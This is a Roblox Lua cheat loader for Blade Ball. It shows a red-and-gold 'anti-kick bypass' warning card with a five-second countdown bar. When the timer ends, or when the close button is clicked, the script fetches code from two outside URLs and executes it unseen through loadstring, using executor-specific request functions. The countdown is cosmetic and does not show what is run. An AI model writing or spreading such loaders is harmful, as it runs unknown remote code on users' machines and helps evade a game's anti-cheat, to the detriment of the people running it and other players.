--// BLADE BALL WARNING UI (ENHANCED RED / BLACK / GOLD - 5s - CLOSE BUTTON)

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")
local CoreGui = game:GetService("CoreGui")

local DURATION = 5.0

local started = false
local function runMainScript()
	if started then return end
	started = true

	local ok, err = pcall(function()
		-- ====== EMBEDDED SCRIPT #1 ======
		local function fetchScript(url)
			-- Coba gunakan game:HttpGet standar terlebih dahulu
			local ok, res = pcall(function()
				return game:HttpGet(url)
			end)
			if ok and res and res ~= "" then
				return res
			end

			-- Cadangan menggunakan request() bawaan executor (sering dibutuhkan di Mobile/Delta)
			local req = (syn and syn.request) or (http and http.request) or http_request or request
			if req then
				local reqOk, response = pcall(function()
					return req({ Url = url, Method = "GET" })
				end)
				if reqOk and response and response.Body then
					return response.Body
				end
			end
			return nil
		end

		local scripts = {
			"https://project-reverse.org/api/run/3a4bd4cb092f4bc3a2dce52291159c6f",
			"https://api.jnkie.com/api/v1/luascripts/public/2fc096ab88d2ab959fce239713bd3e165f03410b4a089f80928238e112258cd4/download"
		}

		for i, url in ipairs(scripts) do
			task.spawn(function()
				local source = fetchScript(url)
				if not source then
					warn("[Delta Debug] Gagal mengambil konten dari URL #" .. i)
					return
				end

				local func, compileErr = loadstring(source)
				if not func then
					warn("[Delta Debug] Gagal compile script #" .. i .. ": " .. tostring(compileErr))
					return
				end

				local runOk, runErr = pcall(func)
				if not runOk then
					warn("[Delta Debug] Error saat menjalankan script #" .. i .. ": " .. tostring(runErr))
				end
			end)

			-- Beri jeda 1.5 detik agar UI atau hook di mobile tidak bertabrakan
			task.wait(1)
		end
		-- ====== END EMBEDDED SCRIPT #1 ======
	end)
	if not ok then
		warn("[BladeBall] Failed to run main script:", err)
	end
end

local function getGuiParent()
	local lp = Players.LocalPlayer
	local pGui = lp and (lp:FindFirstChildOfClass("PlayerGui") or lp:WaitForChild("PlayerGui", 5))

	local okHu, hu = pcall(function()
		return gethui and gethui()
	end)
	if okHu and typeof(hu) == "Instance" then
		return hu
	end

	local okCore = pcall(function()
		return CoreGui:GetChildren()
	end)
	if okCore then
		return CoreGui
	end

	return pGui
end

local parentGui = getGuiParent()
if not parentGui then
	runMainScript()
	return
end

pcall(function()
	local old = parentGui:FindFirstChild("BladeBallWarningUI")
	if old then old:Destroy() end
end)

local function addCorner(inst, radius)
	pcall(function()
		local c = Instance.new("UICorner")
		c.CornerRadius = UDim.new(0, radius)
		c.Parent = inst
	end)
end

local function addStroke(inst, color, thickness, transparency)
	local stroke
	pcall(function()
		stroke = Instance.new("UIStroke")
		stroke.Color = color
		stroke.Thickness = thickness or 1.5
		stroke.Transparency = transparency or 0
		stroke.ApplyStrokeMode = Enum.StrokeMode.Border
		stroke.Parent = inst
	end)
	return stroke
end

local function addGradient(inst, keypoints, rotation)
	local grad
	pcall(function()
		grad = Instance.new("UIGradient")
		grad.Color = ColorSequence.new(keypoints)
		if rotation then
			grad.Rotation = rotation
		end
		grad.Parent = inst
	end)
	return grad
end

local screenGui
local closed = false

local function finishAndRun()
	if closed then return end
	closed = true

	pcall(function()
		if screenGui and screenGui.Parent then
			screenGui:Destroy()
		end
	end)

	runMainScript()
end

local okUI, uiErr = pcall(function()
	screenGui = Instance.new("ScreenGui")
	screenGui.Name = "BladeBallWarningUI"
	screenGui.ResetOnSpawn = false
	screenGui.IgnoreGuiInset = true
	screenGui.DisplayOrder = 999999
	screenGui.Parent = parentGui

	local aura = Instance.new("Frame")
	aura.Name = "OuterAura"
	aura.Size = UDim2.fromOffset(536, 276)
	aura.Position = UDim2.fromScale(0.5, 0.5)
	aura.AnchorPoint = Vector2.new(0.5, 0.5)
	aura.BackgroundColor3 = Color3.fromRGB(220, 38, 56)
	aura.BackgroundTransparency = 0.78
	aura.BorderSizePixel = 0
	aura.Parent = screenGui

	addCorner(aura, 18)
	addGradient(aura, {
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(255, 200, 70)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(190, 20, 40)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 185, 55)),
	}, 45)

	local card = Instance.new("Frame")
	card.Name = "WarningCard"
	card.Size = UDim2.fromOffset(524, 264)
	card.Position = UDim2.fromScale(0.5, 0.5)
	card.AnchorPoint = Vector2.new(0.5, 0.5)
	card.BackgroundColor3 = Color3.fromRGB(14, 11, 13)
	card.BackgroundTransparency = 0
	card.BorderSizePixel = 0
	card.ClipsDescendants = true
	card.Parent = screenGui

	addCorner(card, 14)
	addGradient(card, {
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(16, 13, 17)),
		ColorSequenceKeypoint.new(0.60, Color3.fromRGB(26, 13, 18)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(48, 11, 18)),
	}, 135)

	local cardStroke = addStroke(card, Color3.fromRGB(255, 205, 80), 2, 0.05)

	local topBar = Instance.new("Frame")
	topBar.Size = UDim2.new(1, 0, 0, 5)
	topBar.Position = UDim2.fromOffset(0, 0)
	topBar.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	topBar.BorderSizePixel = 0
	topBar.Parent = card

	addGradient(topBar, {
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(215, 34, 52)),
		ColorSequenceKeypoint.new(0.50, Color3.fromRGB(255, 208, 82)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(215, 34, 52)),
	}, 0)

	local badge = Instance.new("TextLabel")
	badge.Size = UDim2.fromOffset(86, 26)
	badge.Position = UDim2.fromOffset(18, 16)
	badge.BackgroundColor3 = Color3.fromRGB(170, 22, 38)
	badge.BorderSizePixel = 0
	badge.Font = Enum.Font.SourceSansBold
	badge.Text = "WARNING"
	badge.TextColor3 = Color3.fromRGB(255, 218, 110)
	badge.TextSize = 14
	badge.Parent = card

	addCorner(badge, 7)
	addStroke(badge, Color3.fromRGB(255, 195, 65), 1, 0.25)

	local title = Instance.new("TextLabel")
	title.Size = UDim2.new(1, -165, 0, 24)
	title.Position = UDim2.fromOffset(114, 13)
	title.BackgroundTransparency = 1
	title.Font = Enum.Font.SourceSansBold
	title.Text = "BLADE BALL // ANTI-KICK BYPASS"
	title.TextColor3 = Color3.fromRGB(255, 208, 82)
	title.TextSize = 18
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.Parent = card

	local subTitle = Instance.new("TextLabel")
	subTitle.Size = UDim2.new(1, -165, 0, 16)
	subTitle.Position = UDim2.fromOffset(114, 34)
	subTitle.BackgroundTransparency = 1
	subTitle.Font = Enum.Font.SourceSans
	subTitle.Text = "PRE-LAUNCH SYSTEM NOTICE  •  5S COUNTDOWN"
	subTitle.TextColor3 = Color3.fromRGB(235, 80, 96)
	subTitle.TextSize = 13
	subTitle.TextXAlignment = Enum.TextXAlignment.Left
	subTitle.Parent = card

	local closeBtn = Instance.new("TextButton")
	closeBtn.Size = UDim2.fromOffset(34, 32)
	closeBtn.Position = UDim2.new(1, -52, 0, 15)
	closeBtn.BackgroundColor3 = Color3.fromRGB(38, 15, 21)
	closeBtn.BorderSizePixel = 0
	closeBtn.Font = Enum.Font.SourceSansBold
	closeBtn.Text = "X"
	closeBtn.TextColor3 = Color3.fromRGB(255, 215, 105)
	closeBtn.TextSize = 17
	closeBtn.AutoButtonColor = false
	closeBtn.Parent = card

	addCorner(closeBtn, 8)
	addStroke(closeBtn, Color3.fromRGB(235, 55, 72), 1.3, 0.1)

	closeBtn.MouseEnter:Connect(function()
		pcall(function()
			TweenService:Create(closeBtn, TweenInfo.new(0.14), {
				BackgroundColor3 = Color3.fromRGB(215, 34, 52)
			}):Play()
		end)
	end)

	closeBtn.MouseLeave:Connect(function()
		pcall(function()
			TweenService:Create(closeBtn, TweenInfo.new(0.14), {
				BackgroundColor3 = Color3.fromRGB(38, 15, 21)
			}):Play()
		end)
	end)

	closeBtn.MouseButton1Click:Connect(function()
		finishAndRun()
	end)

	local divider = Instance.new("Frame")
	divider.Size = UDim2.new(1, -36, 0, 1)
	divider.Position = UDim2.fromOffset(18, 56)
	divider.BackgroundColor3 = Color3.fromRGB(160, 115, 35)
	divider.BackgroundTransparency = 0.45
	divider.BorderSizePixel = 0
	divider.Parent = card

	local box = Instance.new("Frame")
	box.Size = UDim2.new(1, -36, 0, 82)
	box.Position = UDim2.fromOffset(18, 66)
	box.BackgroundColor3 = Color3.fromRGB(24, 14, 19)
	box.BorderSizePixel = 0
	box.Parent = card

	addCorner(box, 9)
	addStroke(box, Color3.fromRGB(145, 96, 28), 1, 0.35)

	local accentLeft = Instance.new("Frame")
	accentLeft.Size = UDim2.new(0, 4, 1, -16)
	accentLeft.Position = UDim2.fromOffset(9, 8)
	accentLeft.BackgroundColor3 = Color3.fromRGB(225, 38, 56)
	accentLeft.BorderSizePixel = 0
	accentLeft.Parent = box

	addCorner(accentLeft, 2)

	local msg = Instance.new("TextLabel")
	msg.Size = UDim2.new(1, -28, 1, -12)
	msg.Position = UDim2.fromOffset(22, 6)
	msg.BackgroundTransparency = 1
	msg.Font = Enum.Font.SourceSans
	msg.Text = "Expect 3–5 seconds of delay or lag while enabling Blade Ball anti-kick bypass. Click X to close now or wait 5s."
	msg.TextColor3 = Color3.fromRGB(252, 248, 245)
	msg.TextSize = 16
	msg.TextWrapped = true
	msg.TextXAlignment = Enum.TextXAlignment.Left
	msg.TextYAlignment = Enum.TextYAlignment.Center
	msg.Parent = box

	local status = Instance.new("TextLabel")
	status.Size = UDim2.new(0.75, -18, 0, 24)
	status.Position = UDim2.fromOffset(18, 158)
	status.BackgroundTransparency = 1
	status.Font = Enum.Font.SourceSansBold
	status.Text = "Enabling anti-kick bypass... (5.0s)"
	status.TextColor3 = Color3.fromRGB(255, 208, 82)
	status.TextSize = 16
	status.TextXAlignment = Enum.TextXAlignment.Left
	status.Parent = card

	local percentLabel = Instance.new("TextLabel")
	percentLabel.Size = UDim2.new(0.25, -18, 0, 24)
	percentLabel.Position = UDim2.new(0.75, 0, 0, 158)
	percentLabel.BackgroundTransparency = 1
	percentLabel.Font = Enum.Font.SourceSansBold
	percentLabel.Text = "0%"
	percentLabel.TextColor3 = Color3.fromRGB(235, 75, 92)
	percentLabel.TextSize = 16
	percentLabel.TextXAlignment = Enum.TextXAlignment.Right
	percentLabel.Parent = card

	local barBg = Instance.new("Frame")
	barBg.Size = UDim2.new(1, -36, 0, 18)
	barBg.Position = UDim2.fromOffset(18, 188)
	barBg.BackgroundColor3 = Color3.fromRGB(36, 19, 25)
	barBg.BorderSizePixel = 0
	barBg.Parent = card

	addCorner(barBg, 9)
	addStroke(barBg, Color3.fromRGB(150, 102, 30), 1, 0.25)

	local barFill = Instance.new("Frame")
	barFill.Size = UDim2.new(0, 0, 1, 0)
	barFill.Position = UDim2.fromOffset(0, 0)
	barFill.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
	barFill.BorderSizePixel = 0
	barFill.Parent = barBg

	addCorner(barFill, 9)
	addGradient(barFill, {
		ColorSequenceKeypoint.new(0.00, Color3.fromRGB(195, 25, 44)),
		ColorSequenceKeypoint.new(0.65, Color3.fromRGB(235, 75, 52)),
		ColorSequenceKeypoint.new(1.00, Color3.fromRGB(255, 208, 82)),
	}, 0)

	local note = Instance.new("TextLabel")
	note.Size = UDim2.new(1, -36, 0, 20)
	note.Position = UDim2.fromOffset(18, 214)
	note.BackgroundTransparency = 1
	note.Font = Enum.Font.SourceSans
	note.Text = "5s timer  •  3–5s anti-kick bypass delay/lag notice  •  Click X to close"
	note.TextColor3 = Color3.fromRGB(190, 175, 172)
	note.TextSize = 14
	note.TextXAlignment = Enum.TextXAlignment.Left
	note.Parent = card

	pcall(function()
		card.Size = UDim2.fromOffset(490, 246)
		aura.Size = UDim2.fromOffset(502, 258)
		TweenService:Create(card, TweenInfo.new(0.24, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
			Size = UDim2.fromOffset(524, 264)
		}):Play()
		TweenService:Create(aura, TweenInfo.new(0.24, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
			Size = UDim2.fromOffset(536, 276)
		}):Play()
	end)

	local elapsed = 0
	while elapsed < DURATION and not closed do
		local dt = RunService.RenderStepped:Wait()
		if closed then break end

		elapsed += dt
		local alpha = math.clamp(elapsed / DURATION, 0, 1)
		local remaining = math.max(0, DURATION - elapsed)
		local pct = math.floor(alpha * 100 + 0.5)

		barFill.Size = UDim2.new(alpha, 0, 1, 0)
		percentLabel.Text = tostring(pct) .. "%"
		status.Text = string.format("Enabling anti-kick bypass... Main script starts in %.1fs", remaining)

		pcall(function()
			local pulse = 0.72 + 0.14 * math.sin(elapsed * 5)
			aura.BackgroundTransparency = pulse
			if cardStroke then
				cardStroke.Transparency = 0.05 + 0.15 * (0.5 + 0.5 * math.cos(elapsed * 4))
			end
		end)
	end

	if not closed then
		barFill.Size = UDim2.fromScale(1, 1)
		percentLabel.Text = "100%"
		status.Text = "Starting main script..."
		task.wait(0.15)
		finishAndRun()
	end
end)

if not okUI then
	warn("[BladeBall] UI error:", uiErr)
	runMainScript()
end
